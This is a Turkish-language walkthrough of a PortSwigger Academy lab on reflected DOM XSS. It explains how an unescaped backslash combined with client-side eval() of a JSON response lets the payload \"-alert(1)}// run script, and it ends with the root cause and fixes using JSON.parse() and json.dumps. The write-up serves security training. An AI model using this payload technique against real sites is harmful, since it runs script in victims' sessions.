---
title: "Reflected DOM XSS"
short_title: "Reflected DOM XSS"
slug: reflected-dom-xss
order: 15
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-dom-xss-reflected"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, dom-xss, reflected-xss, json, owasp-a03]
description: "Sunucu arama terimini bir JSON yanıtına yansıtıyor; istemci tarafı JavaScript bu yanıtı eval() ile işlediğinden, sunucu tarafındaki yetersiz kaçışlama atlanarak kod çalıştırılabiliyor."
tldr:
  vuln: "Reflected DOM XSS — sunucu JSON'a yansıtıyor, istemci `eval()` ile işliyor"
  impact: "Kurbanın oturumunda keyfi JavaScript çalıştırma"
  root_cause: "Sunucu yalnızca `\"` karakterini kaçışlıyor ama `\\` karakterini kaçışlamıyor; istemci JSON'u `eval()` ile ayrıştırıyor"
  fix: "`eval()` yerine `JSON.parse()` kullanımı ve sunucu tarafında tam JSON kaçışlama"
---

## Senaryo

Blog uygulamasının arama sonuçları, bir JavaScript dosyası tarafından istemci tarafında işleniyor. Hedef, `alert()` fonksiyonunu çağıran bir XSS saldırısı gerçekleştirmek.

## Keşif

Arama yapıldığında sayfa bir AJAX isteği gönderiyor:

```http
GET /search-results?search=test HTTP/2
Host: <lab-id>.web-security-academy.net
```

Yanıt JSON formatında:

```json
{"results":[],"searchTerm":"test"}
```

Bu JSON'u işleyen JavaScript dosyası `searchResults.js`:

```javascript
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
    if (this.readyState == 4 && this.status == 200) {
        eval('var searchResultsObj = ' + this.responseText);
        displaySearchResults(searchResultsObj);
    }
};
```

JSON yanıtı `eval()` ile değerlendiriliyor — bu kritik bir sink.

## Analiz

Sunucu, `searchTerm` değerindeki çift tırnağı (`"`) ters eğik çizgiyle kaçışlıyor:

```http
GET /search-results?search=test" HTTP/2
```

```json
{"results":[],"searchTerm":"test\""}
```

Bu, doğrudan çift tırnak ile JSON string'inden çıkmayı engelliyor. Ancak sunucu **ters eğik çizgiyi (`\`) kaçışlamıyor**. Bu, sunucunun koyduğu kaçışlamayı etkisiz kılmaya olanak tanır:

```http
GET /search-results?search=test\" HTTP/2
```

Sunucu `"` karakterinin önüne `\` koyar → `test\\"`. Ama biz zaten bir `\` göndermiştik, sonuç: `test\\"`. Burada ilk `\\` bir kaçışlanmış ters eğik çizgidir (literal `\`), ikinci `"` ise artık **kaçışlanmamıştır** ve string'i kapatır.

## İstismar

JSON string'inden çıkıp `eval()` bağlamında kod çalıştırmak için:

```text
\"-alert(1)}//
```

Sunucu bu girdiyi işleyince:

```json
{"results":[],"searchTerm":"\\"-alert(1)}//"}
```

`eval()` bunu değerlendirirken:
1. `\\` → literal ters eğik çizgi
2. `"` → string'i kapatır
3. `-alert(1)` → çıkarma operatörü ve fonksiyon çağrısı
4. `}` → nesne literal'ini kapatır
5. `//` → kalan kısmı yorum satırına çevirir

Payload URL'e yerleştirilir:

```text
https://<lab-id>.web-security-academy.net/?search=\"-alert(1)}//
```

> **NOT** Bu zafiyet **hem reflected hem DOM XSS** özelliği taşır: girdi sunucudan yansıyor (reflected) ama zafiyet istemci tarafında `eval()` ile tetikleniyor (DOM). Bu hibrit yapı nedeniyle "reflected DOM XSS" olarak sınıflandırılır.
{: .note }

## Kök neden

İki ayrı hata bir araya geliyor:

1. **Sunucu tarafı:** `"` kaçışlanıyor ama `\` kaçışlanmıyor. Bu, saldırganın sunucunun kaçışlamasını ters eğik çizgiyle etkisiz kılmasına izin veriyor.
2. **İstemci tarafı:** JSON yanıtı `JSON.parse()` yerine `eval()` ile ayrıştırılıyor. `eval()` JSON'un ötesinde keyfi JavaScript kodunu da çalıştırır.

## Düzeltme

İstemci tarafında `eval()` yerine `JSON.parse()` kullanılmalı:

```javascript
var searchResultsObj = JSON.parse(this.responseText);
```

`JSON.parse()` yalnızca geçerli JSON'u kabul eder; enjekte edilen JavaScript kodu bir parse hatası verir ve çalışmaz.

Sunucu tarafında da tam JSON kaçışlama uygulanmalı:

```python
import json
response = json.dumps({"results": results, "searchTerm": user_input})
```

`json.dumps` tüm özel karakterleri (`"`, `\`, kontrol karakterleri) doğru şekilde kaçışlar.

## Çıkarımlar

- `eval()` ile JSON ayrıştırma tarihi bir anti-pattern'dir. Modern uygulamalarda `JSON.parse()` kullanılmalı; `eval()` hiçbir bağlamda güvenilir kullanıcı girdisi işlememeli.
- Reflected DOM XSS, sunucu tarafında girdi yanıtta görünür ama zafiyet istemcidedir. WAF'lar sunucu yanıtını tarayabilir ama istemci tarafındaki `eval()` kullanımını tespit edemez.
- Kaçışlama zincirlerinde **ters eğik çizginin kendisinin kaçışlanmaması** yaygın bir hatadır. `\"` korumasını `\\` ile atlatmak sık karşılaşılan bir tekniktir.
